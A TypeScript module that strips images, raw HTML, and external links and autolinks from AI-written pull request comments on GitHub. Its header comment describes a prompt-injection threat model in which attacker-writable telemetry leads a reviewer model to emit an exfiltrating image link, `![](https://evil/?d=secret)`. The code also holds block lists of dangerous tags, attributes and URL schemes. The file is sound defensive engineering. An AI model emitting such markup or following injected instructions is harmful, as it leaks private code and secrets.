/**
 * Sanitizes model-authored and telemetry-derived markdown before it is posted to GitHub.
 *
 * A pull request reviewer on a private repository can read both private source and attacker-writable
 * telemetry (ingested via public browser keys). Without sanitization, a prompt injection could
 * embed `![](https://evil/?d=secret)` or `<img src=...>` (zero-click exfiltration via GitHub's Camo
 * proxy) or external links. This module strips all images, raw HTML media/link/active tags and
 * tags with URL/active attributes, non-allowlisted link reference definitions, and external links
 * and autolinks, while preserving closed, unindented fenced code blocks outside HTML blocks (including
 * ```` ```suggestion ````) and links to the same repository or Maple's own domains. Inline code spans
 * are sanitized like prose, since GitHub does not always parse them as code.
 */
import { Array as Arr, Option, Schema, String as Str } from "effect"

export interface SanitizePrMarkdownOptions {
	/** Repository web URL (e.g. `https://github.com/acme/web`); links under this repo stay clickable. */
	readonly repositoryUrl?: string | undefined
}

interface RepoAllowlist {
	readonly origin: string
	/** Lowercased `/owner/repo` without trailing slash. */
	readonly path: string
}

interface Allowlist {
	readonly repo: RepoAllowlist | undefined
}

const LINK_REMOVED = "(link removed)"
const CONTENT_REMOVED = "(content removed)"
const MAX_PASSES = 8

const decodeUrl = Schema.decodeUnknownOption(Schema.URLFromString)

const parseAllowlist = (repositoryUrl: string | undefined): Allowlist => {
	if (repositoryUrl === undefined) return { repo: undefined }
	const parsed = decodeUrl(Str.trim(repositoryUrl))
	if (Option.isNone(parsed)) return { repo: undefined }
	const url = parsed.value
	if (url.protocol !== "https:" || url.username !== "" || url.password !== "") {
		return { repo: undefined }
	}
	const cleanPath = Str.toLowerCase(Str.replace(/\/+$/, "")(url.pathname))
	// Require at least `/owner/repo` so a bare host like `https://github.com` never allowlists all of GitHub.
	const segments = Arr.filter(Str.split("/")(cleanPath), Str.isNonEmpty)
	if (segments.length < 2) return { repo: undefined }
	return {
		repo: {
			origin: Str.toLowerCase(url.origin),
			path: cleanPath,
		},
	}
}

const NAMED_ENTITIES: ReadonlyMap<string, string> = new Map([
	["amp", "&"],
	["apos", "'"],
	["bsol", "\\"],
	["colon", ":"],
	["commat", "@"],
	["gt", ">"],
	["lt", "<"],
	["nbsp", " "],
	["newline", "\n"],
	["num", "#"],
	["percnt", "%"],
	["period", "."],
	["quest", "?"],
	["quot", '"'],
	["sol", "/"],
	["tab", "\t"],
])

const ENTITY_PATTERN = /&(?:#x([0-9a-fA-F]{1,6});?|#([0-9]{1,7});?|([a-zA-Z]{2,12});)/g

/** Decodes numeric and URL-relevant named HTML character references before URL/attribute checks. */
const decodeHtmlEntities = (value: string): string => {
	let out = ""
	let last = 0
	ENTITY_PATTERN.lastIndex = 0
	let match = ENTITY_PATTERN.exec(value)
	while (match !== null) {
		const [full, hex, dec, named] = match
		let replacement: string | undefined
		if (hex !== undefined) {
			const code = Number.parseInt(hex, 16)
			replacement = code > 0 && code <= 0x10ffff ? String.fromCodePoint(code) : ""
		} else if (dec !== undefined) {
			const code = Number.parseInt(dec, 10)
			replacement = code > 0 && code <= 0x10ffff ? String.fromCodePoint(code) : ""
		} else if (named !== undefined) {
			replacement = NAMED_ENTITIES.get(Str.toLowerCase(named))
		}
		if (replacement !== undefined) {
			out += Str.slice(last, match.index)(value)
			out += replacement
			last = match.index + full.length
		}
		match = ENTITY_PATTERN.exec(value)
	}
	return last === 0 ? value : `${out}${Str.slice(last)(value)}`
}

const unescapeCommonMark = Str.replace(/\\([!"#$%&'()*+,\-./:;<=>?@[\\\]^_`{|}~])/g, "$1")

const hasUnsafeUrlChar = (value: string): boolean => {
	for (let i = 0; i < value.length; i++) {
		const ch = value[i]
		if (ch === undefined) continue
		const code = Option.getOrElse(Str.charCodeAt(0)(ch), () => 0)
		if (code <= 0x20 || code === 0x7f || ch === "\\" || /\s/.test(ch)) return true
	}
	return false
}

/** Returns the safe URL to emit when `raw` is allowlisted, or `undefined` when it must be blocked. */
const resolveAllowedUrl = (raw: string, allowlist: Allowlist): string | undefined => {
	const trimmedRaw = Str.trim(raw)
	if (trimmedRaw === "") return undefined
	const decoded = Str.trim(decodeHtmlEntities(unescapeCommonMark(trimmedRaw)))
	if (decoded === "" || hasUnsafeUrlChar(decoded)) return undefined
	const parsed = decodeUrl(decoded)
	if (Option.isNone(parsed)) return undefined
	const url = parsed.value
	if (url.protocol !== "https:" || url.username !== "" || url.password !== "") return undefined
	// Reject dot-segments or encoded path separators/dots in the raw path (not the query) that could
	// escape the repository prefix; checked before URL parsing normalizes them away.
	const rawPath = Str.replace(/[?#].*$/s, "")(decoded)
	if (/(?:^|\/)\.\.(?:\/|$)|%2e%2e|%2f|%5c/i.test(rawPath)) return undefined

	const host = Str.toLowerCase(url.hostname)
	const isMaple = (host === "maple.dev" || Str.endsWith(".maple.dev")(host)) && url.port === ""
	const isSameRepo =
		allowlist.repo !== undefined &&
		Str.toLowerCase(url.origin) === allowlist.repo.origin &&
		(Str.toLowerCase(url.pathname) === allowlist.repo.path ||
			Str.startsWith(`${allowlist.repo.path}/`)(Str.toLowerCase(url.pathname)))

	if (!isMaple && !isSameRepo) return undefined
	// Emit the canonical parsed URL whenever raw text carried entities or escapes, avoiding parser differentials.
	return /[\\]|&(?:#|[a-zA-Z]+;)/i.test(trimmedRaw) ? url.href : trimmedRaw
}

/** Serializes a validated URL as a bare GFM destination: spaces, parens and angle brackets are encoded. */
const serializeDest = (url: string): string =>
	Str.replace(
		/>/g,
		"%3E",
	)(
		Str.replace(
			/</g,
			"%3C",
		)(Str.replace(/\)/g, "%29")(Str.replace(/\(/g, "%28")(Str.replace(/ /g, "%20")(url)))),
	)

/** An angle-bracket destination may hold literal spaces, which GitHub encodes; encode them before checks. */
const encodeAngleSpaces = Str.replace(/ /g, "%20")

const normalizeLabel = (label: string): string => Str.toLowerCase(Str.replace(/\s+/g, " ")(Str.trim(label)))

interface Segment {
	readonly kind: "fence" | "text"
	readonly text: string
}

const OPEN_FENCE = /^ {0,3}(`{3,}|~{3,})(.*)$/
const CLOSE_FENCE = /^ {0,3}(`{3,}|~{3,})[ \t]*$/
/** A line that could open an HTML block (also inside quotes or list items), which can swallow later fences. */
const HTML_BLOCK_START = /^[ \t]*(?:>[ \t]*)*(?:(?:[-+*]|\d{1,9}[.)])[ \t]+)*</
/** HTML blocks that run past blank lines (comments, CDATA, `<pre>`, ...): no later fence is trusted. */
const HTML_RAW_BLOCK_START =
	/^[ \t]*(?:>[ \t]*)*(?:(?:[-+*]|\d{1,9}[.)])[ \t]+)*<(?:[!?]|(?:script|pre|style|textarea)(?:[\s>]|$))/i

/**
 * Splits markdown into closed fenced code blocks (kept verbatim) and non-fence text segments.
 * An unclosed fence is NOT trusted as protected text (its contents are still sanitized) and its
 * closing delimiter is returned so callers can close it and prevent fence-inversion attacks against
 * later code blocks in the same GitHub comment.
 */
const splitFences = (
	markdown: string,
): { readonly segments: ReadonlyArray<Segment>; readonly unclosedFence: string | undefined } => {
	const normalized = Str.replace(/\r\n?/g, "\n")(markdown)
	const lines = Str.split("\n")(normalized)
	const segments: Array<Segment> = []
	let textBuf: Array<string> = []
	let unclosedFence: string | undefined
	// Fences are only trusted where GitHub surely sees one: unindented, outside any HTML block.
	let htmlUntilBlank = false
	let htmlForever = false

	const flushText = () => {
		if (textBuf.length > 0) {
			segments.push({ kind: "text", text: Arr.join(textBuf, "\n") })
			textBuf = []
		}
	}

	let i = 0
	while (i < lines.length) {
		const line = lines[i] ?? ""
		const open = OPEN_FENCE.exec(line)
		const marker = open?.[1]
		const info = open?.[2] ?? ""
		const isBacktick = marker !== undefined && Str.startsWith("`")(marker)
		// CommonMark §4.5: backtick fence info strings may not contain backticks.
		if (marker !== undefined && (!isBacktick || !Str.includes("`")(info))) {
			const fenceChar = isBacktick ? "`" : "~"
			let closeIdx = -1
			for (let j = i + 1; j < lines.length; j++) {
				const close = CLOSE_FENCE.exec(lines[j] ?? "")
				const closeMarker = close?.[1]
				if (
					closeMarker !== undefined &&
					Str.startsWith(fenceChar)(closeMarker) &&
					closeMarker.length >= marker.length
				) {
					closeIdx = j
					break
				}
			}
			if (closeIdx !== -1 && (htmlUntilBlank || htmlForever || !/^[`~]/.test(line))) {
				// GitHub may read these lines as HTML or list item content, so they are sanitized instead.
				textBuf.push(...lines.slice(i, closeIdx + 1))
				i = closeIdx + 1
				continue
			}
			if (closeIdx !== -1) {
				flushText()
				segments.push({ kind: "fence", text: Arr.join(lines.slice(i, closeIdx + 1), "\n") })
				i = closeIdx + 1
				continue
			}
			// Unclosed fence: flush preceding paragraph lines first so inline code spans cannot
			// pair across a block-interrupting fence opener, then sanitize the fence lines too.
			flushText()
			unclosedFence = marker
			segments.push({ kind: "text", text: Arr.join(lines.slice(i), "\n") })
			break
		}
		if (Str.trim(line) === "") htmlUntilBlank = false
		else if (HTML_RAW_BLOCK_START.test(line)) htmlForever = true
		else if (HTML_BLOCK_START.test(line)) htmlUntilBlank = true
		textBuf.push(line)
		i += 1
	}
	flushText()
	return { segments, unclosedFence }
}

// Any indentation: inside list items (`10. `, nested lists) GitHub still reads a 4+ space line as a definition.
const REF_DEF_PREFIX =
	/^(?:[ \t]*(?:>|(?:[-+*]|\d{1,9}[.)])(?=[ \t])))*[ \t]*\[((?:\\[^\n]|[^\\\]\n])+)\]:[ \t]*(.*)$/

// A label left open at the end of a line, possibly continued on later lines of the same paragraph.
// Label alternatives are disjoint (a backslash always starts an escape), so matching stays linear.
const REF_LABEL_OPEN = /^(?:[ \t]*(?:>|(?:[-+*]|\d{1,9}[.)])(?=[ \t])))*[ \t]*\[((?:\\[^\n]|[^\\\]\n])*\\?)$/
// GitHub's cmark caps labels at 999 characters; a little slack only drops more, and bounds the lookahead.
const MAX_REF_LABEL_LENGTH = 1100

/**
 * Scans a label continuation line: the index of its closing `]:`, "more" when the label goes on,
 * or "bad" on an unescaped bracket that cannot belong to a label (CommonMark forbids them).
 */
const scanLabelLine = (line: string): number | "more" | "bad" => {
	let pos = 0
	while (pos < line.length) {
		const ch = line[pos]
		if (ch === "\\") pos += 2
		else if (ch === "[") return "bad"
		else if (ch === "]") return line[pos + 1] === ":" ? pos : "bad"
		else pos += 1
	}
	return "more"
}

/** A definition starting at line `start`: its label, the text after `]:`, and the line holding `]:`. */
const findRefDefinition = (
	lines: ReadonlyArray<string>,
	start: number,
): { readonly label: string; readonly rest: string; readonly end: number } | undefined => {
	const line = lines[start] ?? ""
	const single = REF_DEF_PREFIX.exec(line)
	if (single !== null) return { label: single[1] ?? "", rest: single[2] ?? "", end: start }
	const open = REF_LABEL_OPEN.exec(line)
	if (open === null) return undefined
	const parts = [open[1] ?? ""]
	let length = parts[0]?.length ?? 0
	let j = start + 1
	while (j < lines.length && length <= MAX_REF_LABEL_LENGTH) {
		const stripped = Str.trim(Str.replace(/^(?:[ \t]*>)*/, "")(lines[j] ?? ""))
		if (stripped === "") return undefined
		const close = scanLabelLine(stripped)
		if (close === "bad") return undefined
		if (close !== "more") {
			parts.push(Str.slice(0, close)(stripped))
			return {
				label: Arr.join(parts, "\n"),
				rest: Str.trimStart(Str.slice(close + 2)(stripped)),
				end: j,
			}
		}
		parts.push(stripped)
		length += stripped.length + 1
		j += 1
	}
	return undefined
}

const extractRefDestination = (rest: string): string | undefined => {
	const trimmed = Str.trim(rest)
	if (trimmed === "") return undefined
	if (Str.startsWith("<")(trimmed)) {
		const end = Str.indexOf(">", 1)(trimmed)
		return Option.isNone(end) ? undefined : encodeAngleSpaces(Str.slice(1, end.value)(trimmed))
	}
	const match = /^[^\s]+/.exec(trimmed)
	return match?.[0]
}

/** End of a `<...>` destination after its first unescaped `>`, or -1 when it never closes. */
const angleDestEnd = (text: string): number => {
	let pos = 1
	while (pos < text.length) {
		const ch = text[pos]
		if (ch === "\\") pos += 2
		else if (ch === ">") return pos + 1
		else if (ch === "<" || ch === "\n") return -1
		else pos += 1
	}
	return -1
}

/** Whether a destination can complete a definition: only a title or nothing may follow it. */
const continuesRefDefinition = (line: string): boolean => {
	const trimmed = Str.trimStart(line)
	const destEnd = Str.startsWith("<")(trimmed)
		? angleDestEnd(trimmed)
		: (/^[^\s]+/.exec(trimmed)?.[0].length ?? 0)
	return destEnd > 0 && /^(?:\s*$|\s+["'(])/.test(Str.slice(destEnd)(trimmed))
}

/**
 * Strips link reference definitions (`[label]: url`) whose destination is not allowlisted,
 * including definitions nested in blockquotes/lists or with the destination on the next line.
 */
const filterRefDefinitions = (text: string, allowlist: Allowlist, definedLabels: Set<string>): string => {
	const lines = Str.split("\n")(text)
	const kept: Array<string> = []
	let i = 0
	while (i < lines.length) {
		const line = lines[i] ?? ""
		const def = findRefDefinition(lines, i)
		if (def !== undefined) {
			const { label, rest, end } = def
			if (Str.trim(label) !== "") {
				const sameLineDest = extractRefDestination(rest)
				// Prose after the destination makes it a paragraph on GitHub, sanitized like other text.
				if (sameLineDest !== undefined && !continuesRefDefinition(rest)) {
					kept.push(...lines.slice(i, end + 1))
					i = end + 1
					continue
				}
				if (sameLineDest !== undefined) {
					const allowed = resolveAllowedUrl(sameLineDest, allowlist)
					if (allowed !== undefined) {
						definedLabels.add(normalizeLabel(label))
						// Emit clean `[label]: url` without unvalidated titles or entities.
						kept.push(`[${label}]: ${serializeDest(allowed)}`)
					}
					i = end + 1
					continue
				}
				// Destination may sit on the following line in CommonMark §4.7.
				const nextLine = lines[end + 1]
				if (nextLine !== undefined) {
					const strippedNext = Str.replace(/^(?:[ \t]*>[ \t]?)*/, "")(nextLine)
					const nextDest = extractRefDestination(strippedNext)
					if (nextDest !== undefined && continuesRefDefinition(strippedNext)) {
						const allowed = resolveAllowedUrl(nextDest, allowlist)
						if (allowed !== undefined) {
							definedLabels.add(normalizeLabel(label))
							kept.push(`[${label}]: ${serializeDest(allowed)}`)
						}
						i = end + 2
						continue
					}
				}
				// Bare `[label]:` with no valid destination: drop to avoid broken reference tricks.
				i = end + 1
				continue
			}
		}
		kept.push(line)
		i += 1
	}
	return Arr.join(kept, "\n")
}

const LINE_FENCE_PREFIX = /^ {0,3}(?:`{3,}|~{3,})/

/** Finds the closing backtick run of exact length `ticks` without crossing a blank line or fence opener. */
const findInlineCodeClose = (text: string, start: number, ticks: number): number => {
	let pos = start
	while (pos < text.length) {
		const ch = text[pos]
		if (ch === "\n") {
			let next = pos + 1
			while (next < text.length && (text[next] === " " || text[next] === "\t")) next += 1
			if (text[next] === "\n") return -1
			if (LINE_FENCE_PREFIX.test(Str.slice(pos + 1)(text))) return -1
			pos += 1
			continue
		}
		if (ch === "`") {
			let run = 0
			while (pos + run < text.length && text[pos + run] === "`") run += 1
			if (run === ticks) return pos
			pos += run
			continue
		}
		pos += 1
	}
	return -1
}

const isBlankLineAt = (text: string, pos: number): boolean => {
	if (text[pos] !== "\n") return false
	let next = pos + 1
	while (next < text.length && (text[next] === " " || text[next] === "\t")) next += 1
	return text[next] === "\n"
}

/**
 * Parses a balanced `[...]` label starting at `openIndex`, respecting escapes and inline code spans.
 * `memo` records the outcome for every opener the scan passes, so unmatched openers stay linear.
 */
const parseBracketed = (
	text: string,
	openIndex: number,
	memo: Map<number, number>,
): { readonly content: string; readonly closeIndex: number } | undefined => {
	const cached = memo.get(openIndex)
	if (cached !== undefined) {
		return cached === -1
			? undefined
			: { content: Str.slice(openIndex + 1, cached)(text), closeIndex: cached }
	}
	const open: Array<number> = [openIndex]
	const fail = () => {
		Arr.forEach(open, (index) => memo.set(index, -1))
		return undefined
	}
	let pos = openIndex + 1
	while (pos < text.length) {
		const ch = text[pos]
		if (isBlankLineAt(text, pos)) return fail()
		if (ch === "\\" && pos + 1 < text.length) {
			pos += 2
			continue
		}
		if (ch === "`") {
			let ticks = 0
			while (pos + ticks < text.length && text[pos + ticks] === "`") ticks += 1
			const close = findInlineCodeClose(text, pos + ticks, ticks)
			pos = close === -1 ? pos + ticks : close + ticks
			continue
		}
		if (ch === "[") {
			open.push(pos)
			pos += 1
			continue
		}
		if (ch === "]") {
			const opener = open.pop()
			if (opener !== undefined) memo.set(opener, pos)
			if (open.length === 0) {
				return { content: Str.slice(openIndex + 1, pos)(text), closeIndex: pos }
			}
			pos += 1
			continue
		}
		pos += 1
	}
	return fail()
}

const skipInlineWs = (text: string, start: number): number | undefined => {
	let pos = start
	let sawNewline = false
	while (pos < text.length) {
		const ch = text[pos]
		if (ch === " " || ch === "\t") {
			pos += 1
			continue
		}
		if (ch === "\n") {
			if (sawNewline) return undefined
			sawNewline = true
			pos += 1
			continue
		}
		break
	}
	return pos
}

// GitHub's cmark rejects a destination nested deeper than this, which also keeps unclosed `[a](x` runs linear.
const MAX_DEST_PAREN_DEPTH = 32

/** Parses CommonMark `(dest "title")` starting at `openParen`, supporting `<url>` and balanced parens. */
const parseLinkDestination = (
	text: string,
	openParen: number,
): { readonly rawDest: string; readonly closeIndex: number } | undefined => {
	const afterOpen = skipInlineWs(text, openParen + 1)
	if (afterOpen === undefined) return undefined
	let pos = afterOpen
	if (text[pos] === ")") return { rawDest: "", closeIndex: pos }

	let rawDest = ""
	if (text[pos] === "<") {
		pos += 1
		const destStart = pos
		let closed = false
		while (pos < text.length) {
			const ch = text[pos]
			if (ch === "\n" || ch === "\r" || ch === "<") return undefined
			if (ch === "\\" && pos + 1 < text.length && text[pos + 1] !== "\n") {
				pos += 2
				continue
			}
			if (ch === ">") {
				rawDest = encodeAngleSpaces(Str.slice(destStart, pos)(text))
				pos += 1
				closed = true
				break
			}
			pos += 1
		}
		if (!closed) return undefined
	} else {
		const destStart = pos
		let parenDepth = 0
		while (pos < text.length) {
			const ch = text[pos]
			if (ch === undefined) break
			if (ch === "\\" && pos + 1 < text.length && text[pos + 1] !== "\n") {
				pos += 2
				continue
			}
			const code = Option.getOrElse(Str.charCodeAt(0)(ch), () => 0)
			if (code <= 0x20 || code === 0x7f) break
			if (ch === "(") {
				parenDepth += 1
				if (parenDepth > MAX_DEST_PAREN_DEPTH) return undefined
				pos += 1
				continue
			}
			if (ch === ")") {
				if (parenDepth === 0) break
				parenDepth -= 1
				pos += 1
				continue
			}
			pos += 1
		}
		rawDest = Str.slice(destStart, pos)(text)
	}

	const afterDest = skipInlineWs(text, pos)
	if (afterDest === undefined) return undefined
	if (text[afterDest] === ")") return { rawDest, closeIndex: afterDest }

	// Optional title (`"..."`, `'...'`, or `(...)`), separated by whitespace from the destination.
	if (afterDest === pos) return undefined
	const quote = text[afterDest]
	if (quote !== '"' && quote !== "'" && quote !== "(") return undefined
	const closeQuote = quote === "(" ? ")" : quote
	pos = afterDest + 1
	let titleClosed = false
	while (pos < text.length) {
		const ch = text[pos]
		if (isBlankLineAt(text, pos)) return undefined
		if (ch === "\\" && pos + 1 < text.length) {
			pos += 2
			continue
		}
		if (quote === "(" && ch === "(") return undefined
		if (ch === closeQuote) {
			pos += 1
			titleClosed = true
			break
		}
		pos += 1
	}
	if (!titleClosed) return undefined
	const afterTitle = skipInlineWs(text, pos)
	if (afterTitle === undefined || text[afterTitle] !== ")") return undefined
	return { rawDest, closeIndex: afterTitle }
}

const AUTOLINK_SCHEMES: ReadonlySet<string> = new Set([
	"blob",
	"data",
	"file",
	"ftp",
	"ftps",
	"git",
	"http",
	"https",
	"irc",
	"ircs",
	"javascript",
	"mailto",
	"ssh",
	"tel",
	"vbscript",
	"xmpp",
])

/** Tags that fetch external resources, embed active/media content, or create forms/scripts. */
const DANGEROUS_HTML_TAGS: ReadonlySet<string> = new Set([
	"applet",
	"area",
	"audio",
	"base",
	"bgsound",
	"embed",
	"form",
	"frame",
	"frameset",
	"iframe",
	"image",
	"img",
	"input",
	"link",
	"marquee",
	"math",
	"meta",
	"object",
	"picture",
	"plaintext",
	"portal",
	"pre",
	"script",
	"source",
	"style",
	"svg",
	"textarea",
	"title",
	"track",
	"video",
	"xmp",
])

/** Tags stripped even if bare after an identifier (never valid TypeScript generic type parameters). */
const ALWAYS_DANGEROUS_EVEN_BARE: ReadonlySet<string> = new Set([
	"audio",
	"embed",
	"iframe",
	"img",
	"object",
	"picture",
	"script",
	"style",
	"svg",
	"video",
])

const DANGEROUS_ATTR_PATTERN =
	/(?:^|[\s/])(?:action|background|cite|data|dynsrc|formaction|href|longdesc|lowsrc|on[a-z]+|ping|poster|src|srcset|style|usemap|xlink:href)\s*=/i

const DANGEROUS_URL_IN_ATTR_PATTERN = /(?:https?:\/\/|data:|javascript:|vbscript:|\/\/)/i

const AUTOLINK_PATTERN = /^<([a-zA-Z][a-zA-Z0-9+.-]{1,31}):([^\s<>]*)>/
const HTML_TAG_START_PATTERN = /^<(\/?)([a-zA-Z][a-zA-Z0-9:-]*)(?=[\s/>]|$)/
const BARE_URL_PATTERN = /^(?:https?:\/\/|www\.)[^\s<>]+/i

/** Finds where an HTML tag ends (at unquoted `>`, or on an unclosed tag at next `<`, blank line, or EOF). */
const scanHtmlTagEnd = (
	text: string,
	start: number,
): { readonly contentEnd: number; readonly tagEnd: number; readonly closed: boolean } => {
	let pos = start
	let quote: "'" | '"' | undefined
	while (pos < text.length) {
		const ch = text[pos]
		if (quote !== undefined) {
			if (ch === quote) quote = undefined
			else if (isBlankLineAt(text, pos)) {
				return { contentEnd: pos, tagEnd: pos, closed: false }
			}
			pos += 1
			continue
		}
		if (ch === '"' || ch === "'") {
			quote = ch
			pos += 1
			continue
		}
		if (ch === ">") {
			return { contentEnd: pos, tagEnd: pos + 1, closed: true }
		}
		if (ch === "<" || isBlankLineAt(text, pos)) {
			return { contentEnd: pos, tagEnd: pos, closed: false }
		}
		pos += 1
	}
	return { contentEnd: pos, tagEnd: pos, closed: false }
}

/** Trims trailing GFM punctuation and unbalanced closing parens/brackets from a bare URL match. */
const trimBareUrl = (raw: string): string => {
	// Delimiter balances are counted once and updated as the suffix shrinks, keeping this linear.
	const count = (c: string) => Str.split(c)(raw).length - 1
	let parens = count(")") - count("(")
	let brackets = count("]") - count("[")
	let end = raw.length
	while (end > 0) {
		const ch = raw[end - 1]
		if (ch === undefined) break
		if (/[.,;:!?*"'~]/.test(ch)) {
			end -= 1
			continue
		}
		if ((ch === ")" && parens > 0) || (ch === "]" && brackets > 0)) {
			if (ch === ")") parens -= 1
			else brackets -= 1
			end -= 1
			continue
		}
		break
	}
	return Str.slice(0, end)(raw)
}

/** Link labels nested deeper than this are dropped whole instead of recursed into (stack safety). */
const MAX_LABEL_DEPTH = 32

const sanitizeInlinePass = (
	text: string,
	allowlist: Allowlist,
	definedLabels: ReadonlySet<string>,
	depth = 0,
): string => {
	let out = ""
	let i = 0
	const brackets = new Map<number, number>()
	while (i < text.length) {
		const ch = text[i]

		// 1. Inline code spans: contents are sanitized too (unchanged when harmless), since a table pipe,
		// block start, HTML tag or comment can end a span GitHub never treats as code.
		if (ch === "`") {
			let ticks = 0
			while (i + ticks < text.length && text[i + ticks] === "`") ticks += 1
			const close = findInlineCodeClose(text, i + ticks, ticks)
			if (close !== -1) {
				const fence = Str.slice(i, i + ticks)(text)
				const content = Str.slice(i + ticks, close)(text)
				const clean = sanitizeInlinePass(content, allowlist, definedLabels, depth + 1)
				// An emptied span is dropped: a bare run of backticks at a line start would open a fence.
				if (clean !== "" || content === "") out += `${fence}${clean}${fence}`
				i = close + ticks
				continue
			}
			out += Str.slice(i, i + ticks)(text)
			i += ticks
			continue
		}

		// 2. Backslash escapes: preserve escaped character so `\![a](url)` is handled as `[a](url)`.
		if (ch === "\\" && i + 1 < text.length) {
			out += Str.slice(i, i + 2)(text)
			i += 2
			continue
		}

		// 3. Markdown images: inline `![alt](dest)`, reference `![alt][ref]` / `![alt][]`, shortcut `![alt]`.
		if (ch === "!" && text[i + 1] === "[") {
			const label = parseBracketed(text, i + 1, brackets)
			if (label !== undefined) {
				const afterLabel = label.closeIndex + 1
				if (text[afterLabel] === "(") {
					const dest = parseLinkDestination(text, afterLabel)
					if (dest !== undefined) {
						i = dest.closeIndex + 1
						continue
					}
				} else if (text[afterLabel] === "[") {
					const ref = parseBracketed(text, afterLabel, brackets)
					if (ref !== undefined) {
						i = ref.closeIndex + 1
						continue
					}
				} else if (definedLabels.size > 0) {
					// GitHub matches labels by Unicode case folding (`ẞ` = `SS`), so any kept definition counts.
					i = afterLabel
					continue
				}
			}
			out += "!"
			i += 1
			continue
		}

		// 4. Markdown links: `[label](dest)`.
		if (ch === "[") {
			const label = parseBracketed(text, i, brackets)
			if (label !== undefined && text[label.closeIndex + 1] === "(") {
				const dest = parseLinkDestination(text, label.closeIndex + 1)
				if (dest !== undefined) {
					if (depth >= MAX_LABEL_DEPTH) {
						out += LINK_REMOVED
						i = dest.closeIndex + 1
						continue
					}
					const cleanLabel = sanitizeInlinePass(label.content, allowlist, definedLabels, depth + 1)
					const allowed = resolveAllowedUrl(dest.rawDest, allowlist)
					if (allowed !== undefined) {
						// Drop links whose sole visible content was a stripped image (`[![img](evil)](safe)`).
						if (Str.trim(cleanLabel) !== "" || Str.trim(label.content) === "") {
							out += `[${cleanLabel}](${serializeDest(allowed)})`
						}
					} else {
						out += cleanLabel
					}
					i = dest.closeIndex + 1
					continue
				}
			}
			out += "["
			i += 1
			continue
		}

		// 5. Angle-bracket autolinks (`<https://...>`) and raw HTML tags (`<img ...>`, `<a ...>`, etc.).
		if (ch === "<") {
			const tail = Str.slice(i)(text)
			const autolink = AUTOLINK_PATTERN.exec(tail)
			if (autolink !== null) {
				const scheme = Str.toLowerCase(autolink[1] ?? "")
				const rest = autolink[2] ?? ""
				if (AUTOLINK_SCHEMES.has(scheme) || Str.startsWith("//")(rest)) {
					const inner = `${autolink[1] ?? ""}:${rest}`
					const allowed = resolveAllowedUrl(inner, allowlist)
					out += allowed !== undefined ? `<${allowed}>` : LINK_REMOVED
					i += autolink[0].length
					continue
				}
			}

			// Comments, CDATA, declarations and processing instructions can hide or swallow later output.
			if (/^<[!?]/.test(tail)) {
				out += "&lt;"
				i += 1
				continue
			}

			const htmlStart = HTML_TAG_START_PATTERN.exec(tail)
			if (htmlStart !== null) {
				const isClosing = htmlStart[1] === "/"
				const tagName = Str.toLowerCase(htmlStart[2] ?? "")
				const afterName = i + 1 + (isClosing ? 1 : 0) + (htmlStart[2]?.length ?? 0)
				const scanned = scanHtmlTagEnd(text, afterName)
				const attrRegion = Str.slice(afterName, scanned.contentEnd)(text)
				const hasAttrs = /[^\s/]/.test(attrRegion)
				const precededByIdent = i > 0 && /[A-Za-z0-9_$]/.test(text[i - 1] ?? "")

				let shouldStrip = false
				if (DANGEROUS_HTML_TAGS.has(tagName)) {
					const looksLikeTsGeneric =
						!isClosing &&
						!hasAttrs &&
						scanned.closed &&
						precededByIdent &&
						!ALWAYS_DANGEROUS_EVEN_BARE.has(tagName)
					shouldStrip = !looksLikeTsGeneric
				} else if (tagName === "a") {
					shouldStrip = isClosing || hasAttrs || !scanned.closed || !precededByIdent
				} else if (hasAttrs) {
					const decodedAttrs = decodeHtmlEntities(attrRegion)
					shouldStrip =
						DANGEROUS_ATTR_PATTERN.test(attrRegion) ||
						DANGEROUS_ATTR_PATTERN.test(decodedAttrs) ||
						DANGEROUS_URL_IN_ATTR_PATTERN.test(decodedAttrs)
				}

				if (shouldStrip) {
					i = scanned.tagEnd
					continue
				}
			}

			out += "<"
			i += 1
			continue
		}

		// 6. GFM bare URL autolinks (`https://...`, `http://...`, `www....`).
		const prev = i > 0 ? text[i - 1] : undefined
		const isW = ch === "w" || ch === "W"
		const isH = ch === "h" || ch === "H"
		const atUrlBoundary =
			prev === undefined || (isW ? !/[A-Za-z0-9_.]/.test(prev) : !/[A-Za-z0-9_]/.test(prev))
		if (atUrlBoundary && (isH || isW)) {
			const match = BARE_URL_PATTERN.exec(Str.slice(i)(text))
			if (match !== null) {
				const matched = trimBareUrl(match[0])
				if (matched.length > 0) {
					const candidate = Str.startsWith("www.")(Str.toLowerCase(matched))
						? `https://${matched}`
						: matched
					const allowed = resolveAllowedUrl(candidate, allowlist)
					// GitHub links a bare `www.` as http, so emit the https URL that passed the check.
					out += allowed !== undefined ? candidate : LINK_REMOVED
					i += matched.length
					continue
				}
			}
		}

		out += ch ?? ""
		i += 1
	}
	return out
}

/**
 * Sanitizes markdown before posting to GitHub: strips all images, raw HTML media/link/active tags
 * and tags carrying URL/active attributes, non-allowlisted link reference definitions, and external
 * links/autolinks. Preserves closed fenced code blocks GitHub surely parses as code (including
 * `suggestion` blocks) and links to `options.repositoryUrl` or `maple.dev` / `*.maple.dev`.
 */
export const sanitizePrMarkdown = (markdown: string, options: SanitizePrMarkdownOptions = {}): string => {
	if (markdown === "") return markdown
	const allowlist = parseAllowlist(options.repositoryUrl)
	const { segments, unclosedFence } = splitFences(markdown)
	const definedLabels = new Set<string>()

	// First pass across all non-fence segments collects allowlisted reference definitions so shortcut
	// images (`![ref]`) referencing them can still be stripped anywhere in the document.
	const afterRefFilter = Arr.map(segments, (segment) =>
		segment.kind === "fence"
			? segment
			: { kind: "text" as const, text: filterRefDefinitions(segment.text, allowlist, definedLabels) },
	)

	const sanitized = Arr.map(afterRefFilter, (segment) => {
		if (segment.kind === "fence") return segment.text
		let current = segment.text
		for (let pass = 0; pass < MAX_PASSES; pass++) {
			const next = sanitizeInlinePass(current, allowlist, definedLabels)
			if (next === current) return current
			current = next
		}
		// Still changing after the last pass: markup could reassemble on it, so none of it is emitted.
		return CONTENT_REMOVED
	})

	const joined = Arr.join(sanitized, "\n")
	return unclosedFence === undefined ? joined : `${joined}\n${unclosedFence}`
}

/**
 * Sanitizes a field rendered on one line (a title, list item or table cell). Newlines are folded
 * first, so nothing the sanitizer would keep as a fenced block can lose its fence afterwards.
 */
export const sanitizePrInline = (value: string, options: SanitizePrMarkdownOptions = {}): string =>
	Str.trim(
		Str.replace(/\s*\n\s*/g, " ")(sanitizePrMarkdown(Str.replace(/\s*[\r\n]\s*/g, " ")(value), options)),
	)
